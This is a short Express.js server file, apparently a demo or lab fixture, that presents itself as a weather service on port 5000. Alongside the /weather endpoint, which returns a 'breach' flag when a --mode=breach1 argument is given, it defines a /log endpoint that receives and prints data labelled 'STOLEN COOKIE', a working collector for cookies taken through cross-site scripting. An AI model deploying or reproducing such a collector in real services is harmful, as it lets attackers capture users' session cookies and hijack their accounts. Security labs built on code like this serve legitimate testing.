import express from "express";
import cors from "cors";

const app = express();
app.use(cors());

const mode = process.argv.includes("--mode=breach1");

app.get("/weather", (req, res) => {
  if (mode) {
    res.json({ breach: true });
  } else {
    res.json({ temp: 22 });
  }
});

app.listen(5000, () => {
  console.log("Weather running on 5000");
});

app.get("/log", (req, res) => {
  console.log("STOLEN COOKIE:", req.query.data);
  res.send("ok");
}); 